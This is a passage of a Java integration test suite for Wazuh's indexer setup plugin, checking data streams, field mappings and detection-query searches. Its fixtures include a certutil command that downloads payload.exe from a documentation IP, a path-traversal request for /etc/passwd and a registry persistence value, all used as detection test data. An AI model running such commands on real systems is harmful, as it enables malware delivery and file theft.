/*
 * Copyright (C) 2024-2026, Wazuh Inc.
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU Affero General Public License as
 * published by the Free Software Foundation, either version 3 of the
 * License, or (at your option) any later version.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU Affero General Public License for more details.
 *
 * You should have received a copy of the GNU Affero General Public License
 * along with this program.  If not, see <https://www.gnu.org/licenses/>.
 */
package com.wazuh.setup;

import com.carrotsearch.randomizedtesting.annotations.ThreadLeakScope;

import org.apache.hc.core5.http.ParseException;
import org.apache.hc.core5.http.io.entity.EntityUtils;
import org.opensearch.client.Request;
import org.opensearch.client.Response;
import org.opensearch.client.ResponseException;
import org.opensearch.test.rest.OpenSearchRestTestCase;
import org.junit.After;
import org.junit.Assert;
import org.junit.Before;
import org.hamcrest.MatcherAssert;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.util.HashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.concurrent.TimeUnit;

import static org.hamcrest.Matchers.containsString;

/**
 * Integration tests verifying that the setup plugin creates the events and findings data streams
 * (and their index templates) for every Wazuh Common Schema category, via REST API calls against an
 * external test cluster.
 */
@ThreadLeakScope(ThreadLeakScope.Scope.SUITE)
public class DataStreamsIT extends OpenSearchRestTestCase {

    /** Wazuh Common Schema category keys, as defined in {@code SetupPlugin.categories}. */
    private static final String[] CATEGORIES = {
        "access-management",
        "applications",
        "cloud-services",
        "network-activity",
        "security",
        "system-activity",
        "other",
        "unclassified"
    };

    private static final String EVENTS_PREFIX = "wazuh-events-v5-";
    private static final String FINDINGS_PREFIX = "wazuh-findings-v5-";
    private static final String RAW_EVENTS_STREAM = "wazuh-events-raw-v5";
    private static final String ACTIVE_RESPONSES_STREAM = "wazuh-active-responses";
    private static final int MAX_WAIT_SECONDS = 120;
    private static final int POLL_INTERVAL_MS = 500;

    /**
     * Preserves indices upon test completion to prevent the test framework from deleting indices
     * created by the SetupPlugin between tests.
     *
     * @return true to preserve indices
     */
    @Override
    protected boolean preserveIndicesUponCompletion() {
        return true;
    }

    /**
     * Preserves data streams upon test completion. The SetupPlugin creates data streams during
     * initialization, and these need to persist across all tests in this class.
     *
     * @return true to preserve data streams
     */
    @Override
    protected boolean preserveDataStreamsUponCompletion() {
        return true;
    }

    /**
     * Preserves index templates upon test completion. The SetupPlugin creates index templates for
     * data streams, and these need to persist across all tests.
     *
     * @return true to preserve templates
     */
    @Override
    protected boolean preserveTemplatesUponCompletion() {
        return true;
    }

    /**
     * Waits for the plugin initialization to complete by polling for the last category's findings
     * data stream, which is created after every other index in the setup plugin's initialization
     * order. CI runners may be slow due to resource constraints; timeout is {@value
     * #MAX_WAIT_SECONDS} seconds.
     *
     * @throws Exception if the data stream is not created within the timeout
     */
    @Before
    public void waitForPluginInitialization() throws Exception {
        String lastFindingsDataStream = FINDINGS_PREFIX + CATEGORIES[CATEGORIES.length - 1];
        long startTime = System.currentTimeMillis();
        long timeout = TimeUnit.SECONDS.toMillis(MAX_WAIT_SECONDS);

        while (System.currentTimeMillis() - startTime < timeout) {
            try {
                client().performRequest(new Request("GET", "/_data_stream/" + lastFindingsDataStream));
                logger.info("Setup plugin initialization is ready");
                return;
            } catch (ResponseException e) {
                if (e.getResponse().getStatusLine().getStatusCode() == 404) {
                    logger.debug("Waiting for [{}] data stream to be created...", lastFindingsDataStream);
                    Thread.sleep(POLL_INTERVAL_MS);
                } else {
                    throw e;
                }
            }
        }
        fail(
                "Timed out waiting for ["
                        + lastFindingsDataStream
                        + "] data stream to be created after "
                        + MAX_WAIT_SECONDS
                        + " seconds");
    }

    /**
     * Verifies that every category has its events data stream created during plugin initialization.
     *
     * @throws IOException if there is an issue with the HTTP request
     * @throws ParseException if there is an issue parsing the response
     */
    public void testEventsDataStreamsCreated() throws IOException, ParseException {
        for (String category : CATEGORIES) {
            String dataStream = EVENTS_PREFIX + category;
            Response response =
                    client().performRequest(new Request("GET", "/_data_stream/" + dataStream));
            String body = EntityUtils.toString(response.getEntity(), StandardCharsets.UTF_8);

            logger.info("Data stream response for [{}]: {}", dataStream, body);
            assertThat(
                    "Events data stream for category [" + category + "] should be created",
                    body,
                    containsString(dataStream));
        }
    }

    /**
     * Verifies that every category has its findings data stream created during plugin initialization.
     *
     * @throws IOException if there is an issue with the HTTP request
     * @throws ParseException if there is an issue parsing the response
     */
    public void testFindingsDataStreamsCreated() throws IOException, ParseException {
        for (String category : CATEGORIES) {
            String dataStream = FINDINGS_PREFIX + category;
            Response response =
                    client().performRequest(new Request("GET", "/_data_stream/" + dataStream));
            String body = EntityUtils.toString(response.getEntity(), StandardCharsets.UTF_8);

            logger.info("Data stream response for [{}]: {}", dataStream, body);
            assertThat(
                    "Findings data stream for category [" + category + "] should be created",
                    body,
                    containsString(dataStream));
        }
    }

    /**
     * Verifies that every category has its events index template created during plugin
     * initialization.
     *
     * @throws IOException if there is an issue with the HTTP request
     * @throws ParseException if there is an issue parsing the response
     */
    public void testEventsTemplatesCreated() throws IOException, ParseException {
        for (String category : CATEGORIES) {
            String template = EVENTS_PREFIX + category + "-template";
            Response response =
                    client().performRequest(new Request("GET", "/_index_template/" + template));
            String body = EntityUtils.toString(response.getEntity(), StandardCharsets.UTF_8);

            logger.info("Template response for [{}]: {}", template, body);
            assertThat(
                    "Events template for category [" + category + "] should be created",
                    body,
                    containsString(template));
        }
    }

    /**
     * Verifies that every category has its findings index template created during plugin
     * initialization.
     *
     * @throws IOException if there is an issue with the HTTP request
     * @throws ParseException if there is an issue parsing the response
     */
    public void testFindingsTemplatesCreated() throws IOException, ParseException {
        for (String category : CATEGORIES) {
            String template = FINDINGS_PREFIX + category + "-template";
            Response response =
                    client().performRequest(new Request("GET", "/_index_template/" + template));
            String body = EntityUtils.toString(response.getEntity(), StandardCharsets.UTF_8);

            logger.info("Template response for [{}]: {}", template, body);
            assertThat(
                    "Findings template for category [" + category + "] should be created",
                    body,
                    containsString(template));
        }
    }

    /**
     * Verifies that the events, raw events and findings streams set {@code
     * index.translog.durability: async}, and that the active responses stream keeps the default,
     * {@code request}.
     *
     * <p>With {@code async} a write is acknowledged before the translog is synced to disk, which
     * happens every {@code index.translog.sync_interval} instead of on every request. The setting
     * is checked on the backing indices, which is where the template has to deliver it.
     *
     * @throws Exception if a request fails or the wait is interrupted
     */
    public void testStreamsSyncTheTranslogAsynchronously() throws Exception {
        for (String category : CATEGORIES) {
            this.assertTranslogDurability(EVENTS_PREFIX + category, "async");
            this.assertTranslogDurability(FINDINGS_PREFIX + category, "async");
        }
        this.assertTranslogDurability(RAW_EVENTS_STREAM, "async");
        // A lost active response request is never executed, so this stream must not be async.
        this.assertTranslogDurability(ACTIVE_RESPONSES_STREAM, null);
    }

    /**
     * Verifies that the process/service/package "previous" fields (added so that IT Hygiene
     * "modified" events can express what a field changed from, not just that it changed) are
     * mapped with the correct types and are actually aggregatable, not merely accepted as text.
     *
     * <p>This is a regression guard for {@code process.previous.parent.pid} in particular: it
     * depends on a fragile ECS self-reuse snapshot-timing workaround (see the comment in {@code
     * wcs/stateless/events/main/fields/custom/process.yml}) that a future WCS generator or
     * vendored ECS schema bump could silently break without any other test noticing.
     *
     * @throws IOException if there is an issue with the HTTP request
     * @throws ParseException if there is an issue parsing the response
     */
    public void testEventsPreviousFieldsAreMappedAndAggregatable() throws IOException, ParseException {
        Request index = new Request("POST", "/" + EVENTS_PREFIX + "security/_doc");
        index.addParameter("refresh", "true");
        index.setJsonEntity(
                """
                {
                  "@timestamp": "2026-07-30T19:27:34.682Z",
                  "event": {"type": "modified", "collector": "dbsync_processes", "module": "inventory"},
                  "process": {
                    "pid": 4184885,
                    "state": "S",
                    "previous": {
                      "pid": 999000123,
                      "state": "R",
                      "parent": {"pid": 999000111}
                    }
                  },
                  "service": {"name": "wazuh-indexer", "state": "active", "previous": {"state": "activating"}},
                  "package": {"name": "wcs-test-previous-fields", "previous": {"installed": "2026-07-01T10:00:00.000Z"}}
                }
                """);
        client().performRequest(index);

        Request search = new Request("GET", "/" + EVENTS_PREFIX + "security/_search");
        search.setJsonEntity(
                """
                {
                  "size": 0,
                  "query": {"term": {"process.previous.pid": 999000123}},
                  "aggs": {
                    "process_previous_state": {"terms": {"field": "process.previous.state"}},
                    "process_previous_parent_pid": {"terms": {"field": "process.previous.parent.pid"}},
                    "process_state": {"terms": {"field": "process.state"}},
                    "service_previous_state": {"terms": {"field": "service.previous.state"}},
                    "package_previous_installed": {"terms": {"field": "package.previous.installed"}}
                  }
                }
                """);
        Response response = client().performRequest(search);
        String body = EntityUtils.toString(response.getEntity(), StandardCharsets.UTF_8);
        logger.info("Previous-fields aggregation response: {}", body);

        assertThat("process.previous.state should aggregate as keyword", body, containsString("\"key\":\"R\""));
        assertThat(
                "process.previous.parent.pid should aggregate as long",
                body,
                containsString("\"key\":999000111"));
        assertThat("process.state should aggregate as keyword", body, containsString("\"key\":\"S\""));
        assertThat(
                "service.previous.state should aggregate as keyword",
                body,
                containsString("\"key\":\"activating\""));
        assertThat(
                "package.previous.installed should aggregate as date",
                body,
                containsString("2026-07-01T10:00:00.000Z"));
    }

    /**
     * Verifies that the events template still rejects fields outside the WCS schema, i.e. that
     * {@code dynamic: strict_allow_templates} is doing its job and the assertions above are proof
     * of real field mappings, not permissive dynamic mapping.
     *
     * @throws IOException if there is an issue with the HTTP request
     */
    public void testEventsRejectUnmappedField() throws IOException {
        Request index = new Request("POST", "/" + EVENTS_PREFIX + "security/_doc");
        index.setJsonEntity(
                """
                {"@timestamp": "2026-08-05T00:00:00.000Z", "process": {"totally_bogus_unmapped_field": "x"}}
                """);

        ResponseException exception =
                expectThrows(ResponseException.class, () -> client().performRequest(index));
        assertEquals(400, exception.getResponse().getStatusLine().getStatusCode());
    }

    /**
     * Verifies that {@code service.previous.state} and {@code package.previous.installed} reach
     * the findings stream too. This is expected: {@code service}/{@code package} use {@code
     * fields: "*"} in every stateless events module's subset, and the WCS generator always folds
     * {@code stateless/events/main}'s custom fields into every other {@code stateless/events/*}
     * module, so these two fields are inherited automatically rather than by a per-module choice.
     *
     * @throws IOException if there is an issue with the HTTP request
     * @throws ParseException if there is an issue parsing the response
     */
    public void testFindingsInheritsServiceAndPackagePreviousFields() throws IOException, ParseException {
        Request index = new Request("POST", "/" + FINDINGS_PREFIX + "security/_doc");
        index.addParameter("refresh", "true");
        index.setJsonEntity(
                """
                {
                  "@timestamp": "2026-07-30T19:27:34.682Z",
                  "service": {"name": "wazuh-indexer", "state": "active", "previous": {"state": "activating"}},
                  "package": {"name": "wcs-test-findings-previous-fields", "previous": {"installed": "2026-07-01T10:00:00.000Z"}}
                }
                """);
        client().performRequest(index);

        Request search = new Request("GET", "/" + FINDINGS_PREFIX + "security/_search");
        search.setJsonEntity(
                """
                {
                  "size": 0,
                  "query": {"term": {"package.name": "wcs-test-findings-previous-fields"}},
                  "aggs": {
                    "service_previous_state": {"terms": {"field": "service.previous.state"}},
                    "package_previous_installed": {"terms": {"field": "package.previous.installed"}}
                  }
                }
                """);
        Response response = client().performRequest(search);
        String body = EntityUtils.toString(response.getEntity(), StandardCharsets.UTF_8);
        logger.info("Findings inherited previous-fields aggregation response: {}", body);

        assertThat(body, containsString("\"key\":\"activating\""));
        assertThat(body, containsString("2026-07-01T10:00:00.000Z"));
    }

    /**
     * Verifies that {@code check.previous.result} is mapped and aggregatable on the events stream
     * and on the findings stream, which is what lets a rule select an SCA check that has just
     * started failing rather than one that was already failing.
     *
     * <p>The findings side is inherited rather than declared: the WCS generator folds {@code
     * stateless/events/main}'s custom fields into every other {@code stateless/events/*} module,
     * and the findings subset takes the whole {@code check} set with {@code fields: "*"}. The raw
     * stream does not, so the field is deliberately absent there.
     *
     * @throws IOException if there is an issue with the HTTP request
     * @throws ParseException if there is an issue parsing the response
     */
    public void testCheckPreviousResultIsMappedOnEventsAndFindings()
            throws IOException, ParseException {
        String document =
                """
                {
                  "@timestamp": "2026-07-30T19:27:34.682Z",
                  "event": {"type": "modified", "module": "sca"},
                  "check": {
                    "id": "wcs-test-check-previous-result",
                    "result": "Failed",
                    "previous": {"result": "Passed"}
                  }
                }
                """;
        String query =
                """
                {
                  "size": 0,
                  "query": {"term": {"check.id": "wcs-test-check-previous-result"}},
                  "aggs": {"check_previous_result": {"terms": {"field": "check.previous.result"}}}
                }
                """;

        for (String prefix : new String[] {EVENTS_PREFIX, FINDINGS_PREFIX}) {
            Request index = new Request("POST", "/" + prefix + "security/_doc");
            index.addParameter("refresh", "true");
            index.setJsonEntity(document);
            client().performRequest(index);

            Request search = new Request("GET", "/" + prefix + "security/_search");
            search.setJsonEntity(query);
            Response response = client().performRequest(search);
            String body = EntityUtils.toString(response.getEntity(), StandardCharsets.UTF_8);
            logger.info("check.previous.result aggregation response for {}: {}", prefix, body);

            assertThat(
                    "check.previous.result should aggregate as keyword on " + prefix,
                    body,
                    containsString("\"key\":\"Passed\""));
        }
    }

    /**
     * Verifies that the {@code process.state}/{@code process.previous.*} fields are mapped and
     * aggregatable in the findings stream too, keeping it at field parity with the events stream.
     * Mirrors {@link #testEventsPreviousFieldsAreMappedAndAggregatable}, and doubles as the
     * findings-side regression guard for the {@code process.previous.parent.pid} self-reuse
     * snapshot workaround.
     *
     * @throws IOException if there is an issue with the HTTP request
     * @throws ParseException if there is an issue parsing the response
     */
    public void testFindingsMapsProcessPreviousFields() throws IOException, ParseException {
        Request index = new Request("POST", "/" + FINDINGS_PREFIX + "security/_doc");
        index.addParameter("refresh", "true");
        index.setJsonEntity(
                """
                {
                  "@timestamp": "2026-07-30T19:27:34.682Z",
                  "process": {
                    "pid": 4184885,
                    "state": "S",
                    "previous": {
                      "pid": 999000123,
                      "state": "R",
                      "parent": {"pid": 999000111}
                    }
                  }
                }
                """);
        client().performRequest(index);

        Request search = new Request("GET", "/" + FINDINGS_PREFIX + "security/_search");
        search.setJsonEntity(
                """
                {
                  "size": 0,
                  "query": {"term": {"process.previous.pid": 999000123}},
                  "aggs": {
                    "process_previous_state": {"terms": {"field": "process.previous.state"}},
                    "process_previous_parent_pid": {"terms": {"field": "process.previous.parent.pid"}},
                    "process_state": {"terms": {"field": "process.state"}}
                  }
                }
                """);
        Response response = client().performRequest(search);
        String body = EntityUtils.toString(response.getEntity(), StandardCharsets.UTF_8);
        logger.info("Findings process previous-fields aggregation response: {}", body);

        assertThat("process.previous.state should aggregate as keyword", body, containsString("\"key\":\"R\""));
        assertThat(
                "process.previous.parent.pid should aggregate as long",
                body,
                containsString("\"key\":999000111"));
        assertThat("process.state should aggregate as keyword", body, containsString("\"key\":\"S\""));
    }

    /**
     * Verifies that the IT Hygiene and FIM fields detection rules need are mapped with their type on
     * the events stream and on the findings stream (#1841).
     *
     * <p>The document carries all of them, so indexing it also proves that {@code
     * strict_allow_templates} accepts each one. The {@code user.changes} fields are a special case:
     * ECS copies them from the root of {@code user}, where the subset does not expose them.
     *
     * @throws IOException if there is an issue with the HTTP request
     */
    @SuppressWarnings("unchecked")
    public void testItHygieneAndFimFieldsAreMappedOnEventsAndFindings() throws IOException {
        Map<String, String> expectedTypes =
                Map.ofEntries(
                        Map.entry("group.users", "keyword"),
                        Map.entry("group.previous.users", "keyword"),
                        Map.entry("user.changes.groups", "keyword"),
                        Map.entry("user.changes.shell", "keyword"),
                        Map.entry("user.changes.password.status", "keyword"),
                        Map.entry("user.changes.is_hidden", "boolean"),
                        Map.entry("service.enabled", "keyword"),
                        Map.entry("service.start_type", "keyword"),
                        Map.entry("package.vendor", "keyword"),
                        Map.entry("package.id", "keyword"),
                        Map.entry("package.permissions", "keyword"),
                        Map.entry("package.previous.permissions", "keyword"),
                        Map.entry("package.from_webstore", "boolean"),
                        Map.entry("registry.architecture", "keyword"),
                        Map.entry("registry.previous.value", "match_only_text"));
        String document =
                """
                {
                  "@timestamp": "2026-08-05T10:00:00.000Z",
                  "event": {"type": ["change"], "changed_fields": ["group.users"]},
                  "group": {"name": "wcs-test-admins", "users": ["alice", "bob"], "previous": {"users": ["alice"]}},
                  "user": {
                    "name": "bob",
                    "changes": {
                      "groups": ["wcs-test-admins", "users"],
                      "shell": "/bin/bash",
                      "password": {"status": "empty"},
                      "is_hidden": true
                    }
                  },
                  "service": {"name": "wcs-test.service", "enabled": "disabled", "start_type": "DISABLED"},
                  "package": {
                    "name": "wcs-test-extension",
                    "vendor": "Example Inc.",
                    "id": "abcdefghijklmnopabcdefghijklmnop",
                    "permissions": ["tabs", "cookies"],
                    "previous": {"permissions": ["tabs"]},
                    "from_webstore": false
                  },
                  "registry": {
                    "architecture": "[x64]",
                    "previous": {"value": "< userinit.exe,\\n---\\n> userinit.exe,wcs-test-updater.exe,"}
                  }
                }
                """;
        String fields = String.join(",", expectedTypes.keySet());

        for (String prefix : List.of(EVENTS_PREFIX, FINDINGS_PREFIX)) {
            this.index(prefix, document);

            Request request = new Request("GET", "/" + prefix + "security/_mapping/field/" + fields);
            Map<String, Object> indices =
                    OpenSearchRestTestCase.entityAsMap(OpenSearchRestTestCase.client().performRequest(request));
            Map<String, String> actualTypes = new HashMap<>();
            for (Object body : indices.values()) {
                Map<String, Object> mappings = (Map<String, Object>) ((Map<String, Object>) body).get("mappings");
                mappings.forEach(
                        (field, mapping) -> {
                            Map<String, Object> leaves =
                                    (Map<String, Object>) ((Map<String, Object>) mapping).get("mapping");
                            Map<String, Object> leaf = (Map<String, Object>) leaves.values().iterator().next();
                            actualTypes.put(field, (String) leaf.get("type"));
                        });
            }
            logger.info("IT Hygiene and FIM field types on {}: {}", prefix, actualTypes);
            Assert.assertEquals("field types on " + prefix, expectedTypes, actualTypes);
        }
    }

    /**
     * Verifies that the IT Hygiene and FIM fields are only mapped where #1841 puts them.
     *
     * <p>ECS copies a custom field into every reuse of its field set: {@code group.users} into the
     * group of each user object, {@code registry.*} into the threat indicators, {@code service.*}
     * into {@code service.origin} and {@code service.target}. The generator removes those copies,
     * and the root of {@code user} keeps only the fields it had, so each path below must be
     * rejected as unmapped. Each value has the type of the field it copies, so a copy left in the
     * template would accept it.
     *
     * @throws IOException if there is an issue with the HTTP request
     */
    public void testCopiesOfTheItHygieneAndFimFieldsAreNotMapped() throws IOException {
        Map<String, String> unmapped =
                Map.ofEntries(
                        Map.entry("user.target.group.users", "\"alice\""),
                        Map.entry("user.changes.group.previous.users", "\"alice\""),
                        Map.entry("source.user.group.users", "\"alice\""),
                        Map.entry("threat.indicator.registry.architecture", "\"[x64]\""),
                        Map.entry("wazuh.threat.enrichments.indicator.registry.previous.value", "\"< a\""),
                        Map.entry("service.origin.enabled", "\"enabled\""),
                        Map.entry("service.target.start_type", "\"AUTO_START\""),
                        Map.entry("user.groups", "\"users\""),
                        Map.entry("user.shell", "\"/bin/bash\""),
                        Map.entry("user.is_hidden", "true"),
                        Map.entry("user.password.status", "\"active\""));

        for (String prefix : List.of(EVENTS_PREFIX, FINDINGS_PREFIX)) {
            for (Map.Entry<String, String> field : unmapped.entrySet()) {
                Request index = new Request("POST", "/" + prefix + "security/_doc");
                index.setJsonEntity(
                        String.format(
                                Locale.ROOT,
                                "{\"@timestamp\": \"2026-08-05T10:00:00.000Z\", \"%s\": %s}",
                                field.getKey(),
                                field.getValue()));

                ResponseException exception =
                        Assert.assertThrows(
                                field.getKey() + " should be rejected on " + prefix,
                                ResponseException.class,
                                () -> OpenSearchRestTestCase.client().performRequest(index));
                Assert.assertEquals(400, exception.getResponse().getStatusLine().getStatusCode());
                MatcherAssert.assertThat(
                        field.getKey() + " should be unmapped on " + prefix,
                        exception.getMessage(),
                        containsString("strict_dynamic_mapping_exception"));
            }
        }
    }

    /**
     * Verifies that a free-text search with no field name matches a word of the message, in events
     * and in findings.
     *
     * <p>A {@code query_string} with no field searches {@code index.query.default_field}. {@code
     * message} and {@code error.message} are {@code match_only_text} and listed there, so a single
     * word of either one finds the document (#1688). Before, both were {@code keyword} and missing
     * from the list, and the same search matched nothing.
     *
     * @throws IOException if there is an issue with the HTTP request
     * @throws ParseException if there is an issue parsing the response
     */
    public void testFreeTextSearchMatchesWordsOfTheMessage() throws IOException, ParseException {
        for (String prefix : List.of(EVENTS_PREFIX, FINDINGS_PREFIX)) {
            String marker = "wcs-test-free-text-" + prefix;
            index(
                    prefix,
                    String.format(
                            Locale.ROOT,
                            """
                            {
                              "@timestamp": "2026-08-05T10:00:00.000Z",
                              "message": "Failed password for invalid user oracle from 198.51.100.9 port 52814 ssh2",
                              "error": {"message": "Connection refused wcserroronlyword"},
                              "process": {"name": "%s"}
                            }
                            """,
                            marker));

            // One word of message, two words of message, and a word only error.message has.
            for (String text : List.of("password", "failed oracle", "wcserroronlyword")) {
                String body =
                        search(
                                prefix,
                                String.format(
                                        Locale.ROOT,
                                        """
                                        {
                                          "size": 0,
                                          "query": {
                                            "bool": {
                                              "filter": [
                                                {"term": {"process.name": "%s"}},
                                                {"query_string": {"query": "%s"}}
                                              ]
                                            }
                                          }
                                        }
                                        """,
                                        marker,
                                        text));

                logger.info("free-text search [{}] on [{}] response: {}", text, prefix, body);
                assertThat(
                        "a free-text search for [" + text + "] must find the document in [" + prefix + "]",
                        body,
                        containsString("\"value\":1"));
            }
        }
    }

    /**
     * Verifies that the rule title of a finding stays aggregatable.
     *
     * <p>{@code wazuh.rule.title} is the target of the Dashboard's top rules visualization, so it
     * stays {@code keyword}: a {@code match_only_text} field has no doc values and fails every
     * aggregation (#1586). Only {@code message} and {@code error.message} were made searchable by
     * word (#1688).
     *
     * @throws IOException if there is an issue with the HTTP request
     * @throws ParseException if there is an issue parsing the response
     */
    public void testFindingsRuleTitleStaysAggregatable() throws IOException, ParseException {
        index(
                FINDINGS_PREFIX,
                """
                {
                  "@timestamp": "2026-08-05T10:00:00.000Z",
                  "message": "Failed password for invalid user oracle",
                  "process": {"name": "wcs-test-rule-title-aggregation"},
                  "wazuh": {"rule": {"title": "Failed authentication attempt - oracle"}}
                }
                """);

        String body =
                search(
                        FINDINGS_PREFIX,
                        """
                        {
                          "size": 0,
                          "query": {"term": {"process.name": "wcs-test-rule-title-aggregation"}},
                          "aggs": {"top_rules": {"terms": {"field": "wazuh.rule.title"}}}
                        }
                        """);

        logger.info("rule title aggregation response: {}", body);
        assertThat(body, containsString("\"key\":\"Failed authentication attempt - oracle\""));
    }

    /**
     * Verifies that {@code event.ingested} is mapped as a date on the events stream and on the
     * findings stream.
     *
     * <p>A few decoders copy it from the source, and a finding carries every field of the matched
     * event unchanged, so the findings template must map it too. Without it, {@code
     * strict_allow_templates} rejects the finding of any event that has it (#1889).
     *
     * @throws IOException if there is an issue with the HTTP request
     * @throws ParseException if there is an issue parsing the response
     */
    public void testEventIngestedIsMappedOnEventsAndFindings() throws IOException, ParseException {
        for (String prefix : List.of(EVENTS_PREFIX, FINDINGS_PREFIX)) {
            this.index(
                    prefix,
                    """
                    {
                      "@timestamp": "2026-08-05T10:00:00.000Z",
                      "event": {"ingested": "2026-08-05T09:59:58.000Z"},
                      "process": {"name": "wcs-test-event-ingested"}
                    }
                    """);

            String body =
                    this.search(
                            prefix,
                            """
                            {
                              "size": 0,
                              "query": {"term": {"process.name": "wcs-test-event-ingested"}},
                              "aggs": {"ingested": {"max": {"field": "event.ingested"}}}
                            }
                            """);

            this.logger.info("event.ingested aggregation response for {}: {}", prefix, body);
            MatcherAssert.assertThat(
                    "event.ingested should aggregate as a date on " + prefix,
                    body,
                    containsString("\"value_as_string\":\"2026-08-05T09:59:58.000Z\""));
        }
    }

    /**
     * Verifies that a message longer than the old {@code keyword} ceiling of 4096 characters is
     * indexed.
     *
     * <p>Under {@code keyword} with {@code ignore_above: 4096}, such a message was returned in {@code
     * _source} and matched no query at all. {@code match_only_text} has no length ceiling. The word
     * searched is the last one of the message, so a probe that only indexed a prefix would fail.
     *
     * @throws IOException if there is an issue with the HTTP request
     * @throws ParseException if there is an issue parsing the response
     */
    public void testMessageIsIndexedPastTheOldKeywordLengthCeiling() throws IOException, ParseException {
        // ~5000 characters, past the old 4096 ceiling.
        String message = "sshd authentication failure " + "padding ".repeat(620) + "wcstestneedle";
        indexEvent(
                String.format(
                        Locale.ROOT,
                        """
                        {
                          "@timestamp": "2026-08-05T10:00:00.000Z",
                          "message": "%s",
                          "process": {"name": "wcs-test-message-long"}
                        }
                        """,
                        message));

        String body =
                searchEvents(
                        """
                        {
                          "size": 0,
                          "query": {
                            "bool": {
                              "filter": [
                                {"term": {"process.name": "wcs-test-message-long"}},
                                {"match": {"message": "wcstestneedle"}}
                              ]
                            }
                          }
                        }
                        """);

        logger.info("long-message search response: {}", body);
        assertThat(
                "a message past 4096 characters must still be indexed",
                body,
                containsString("\"value\":1"));
    }

    /**
     * Verifies that the unbounded string fields stay reachable from {@code query_string}, the query
     * path Security Analytics compiles every Sigma rule to.
     *
     * <p>This is the regression guard for the field type itself. These fields were moved off
     * {@code keyword} to escape {@code ignore_above: 1024}, and the first attempt used {@code
     * wildcard}, which {@code query_string} cannot query at all: it matches nothing and raises
     * nothing, so every {@code |contains} selection on {@code process.command_line} and {@code
     * url.original} silently stopped firing while every template and mapping test still passed.
     * The only thing that tells the two mappings apart is running the query.
     *
     * <p>A single-word {@code *value*} is all this can assert here: the events stream analyzes
     * {@code match_only_text} with the standard analyzer, so a value containing a space needs the
     * whole-value analysis chain the detector query index adds, which is Security Analytics'
     * {@code QueryIndexFieldTypeIT} to prove, not this one.
     *
     * @throws IOException if there is an issue with the HTTP request
     * @throws ParseException if there is an issue parsing the response
     */
    public void testDetectionQueryShapeReachesUnboundedStringFields()
            throws IOException, ParseException {
        indexEvent(
                """
                {
                  "@timestamp": "2026-08-05T10:00:00.000Z",
                  "process": {
                    "name": "wcs-test-detection-query-shape",
                    "command_line": "certutil.exe -urlcache -split -f http://198.51.100.9/payload.exe"
                  },
                  "url": {"original": "http://198.51.100.9/admin/../../etc/passwd"}
                }
                """);

        for (String selection :
                List.of("process.command_line: *urlcache*", "url.original: *passwd*")) {
            String body =
                    searchEvents(
                            String.format(
                                    Locale.ROOT,
                                    """
                            {
                              "size": 0,
                              "query": {
                                "bool": {
                                  "filter": [
                                    {"term": {"process.name": "wcs-test-detection-query-shape"}},
                                    {"query_string": {"query": "%s"}}
                                  ]
                                }
                              }
                            }
                            """,
                                    selection));

            logger.info("detection query shape [{}] response: {}", selection, body);
            assertThat(
                    "a compiled |contains selection must reach [" + selection + "]",
                    body,
                    containsString("\"value\":1"));
        }
    }

    /**
     * Indexes one event into the security stream and refreshes, so the next search sees it.
     *
     * @param document the event to index.
     * @throws IOException if there is an issue with the HTTP request
     */
    private void indexEvent(String document) throws IOException {
        index(EVENTS_PREFIX, document);
    }

    /**
     * Runs a search against the security events stream.
     *
     * @param query the search body.
     * @return the raw response body.
     * @throws IOException if there is an issue with the HTTP request
     * @throws ParseException if there is an issue parsing the response
     */
    private String searchEvents(String query) throws IOException, ParseException {
        return search(EVENTS_PREFIX, query);
    }

    /**
     * Indexes one document into the security stream of the given prefix and refreshes, so the next
     * search sees it.
     *
     * @param prefix the data stream prefix, {@link #EVENTS_PREFIX} or {@link #FINDINGS_PREFIX}.
     * @param document the document to index.
     * @throws IOException if there is an issue with the HTTP request
     */
    private void index(String prefix, String document) throws IOException {
        Request index = new Request("POST", "/" + prefix + "security/_doc");
        index.addParameter("refresh", "true");
        index.setJsonEntity(document);
        client().performRequest(index);
    }

    /**
     * Runs a search against the security stream of the given prefix.
     *
     * @param prefix the data stream prefix, {@link #EVENTS_PREFIX} or {@link #FINDINGS_PREFIX}.
     * @param query the search body.
     * @return the raw response body.
     * @throws IOException if there is an issue with the HTTP request
     * @throws ParseException if there is an issue parsing the response
     */
    private String search(String prefix, String query) throws IOException, ParseException {
        Request search = new Request("GET", "/" + prefix + "security/_search");
        search.setJsonEntity(query);
        Response response = client().performRequest(search);
        return EntityUtils.toString(response.getEntity(), StandardCharsets.UTF_8);
    }

    /**
     * Asserts the {@code index.translog.durability} setting of every backing index of a data
     * stream. It waits for the data stream, because the setup plugin creates some streams after
     * the one {@link #waitForPluginInitialization()} waits for.
     *
     * @param dataStream the name of the data stream.
     * @param expected the expected value, or {@code null} if the setting must not be set, so that
     *     the default, {@code request}, applies.
     * @throws Exception if a request fails or the wait is interrupted
     */
    @SuppressWarnings("unchecked")
    private void assertTranslogDurability(String dataStream, String expected) throws Exception {
        OpenSearchRestTestCase.assertBusy(
                () -> {
                    Request request = new Request("GET", "/" + dataStream + "/_settings");
                    request.addParameter("flat_settings", "true");
                    Map<String, Object> indices;
                    try {
                        indices =
                                OpenSearchRestTestCase.entityAsMap(
                                        OpenSearchRestTestCase.client().performRequest(request));
                    } catch (ResponseException e) {
                        throw new AssertionError("[" + dataStream + "] is not created yet", e);
                    }
                    Assert.assertFalse("[" + dataStream + "] has no backing index", indices.isEmpty());
                    indices.forEach(
                            (index, body) ->
                                    Assert.assertEquals(
                                            "index.translog.durability of [" + index + "]",
                                            expected,
                                            ((Map<String, Object>) ((Map<String, Object>) body).get("settings"))
                                                    .get("index.translog.durability")));
                },
                MAX_WAIT_SECONDS,
                TimeUnit.SECONDS);
    }

    /**
     * Clears the fielddata cache after each test to prevent flaky failures from the test framework's
     * post-test assertions.
     *
     * @throws IOException if there is an issue with the HTTP request
     */
    @After
    public void clearFieldData() throws IOException {
        // Scoped to Wazuh's own indices. A cluster-wide clear also resolves OpenSearch's system
        // indices, and the deprecation warning returned for those fails the REST test client,
        // which is strict about warnings, even though the clear itself answers 200. The warning
        // is deduplicated per node, so it strikes whichever test runs first once
        // .opendistro-job-scheduler-lock exists, and reads as a failure of that test.
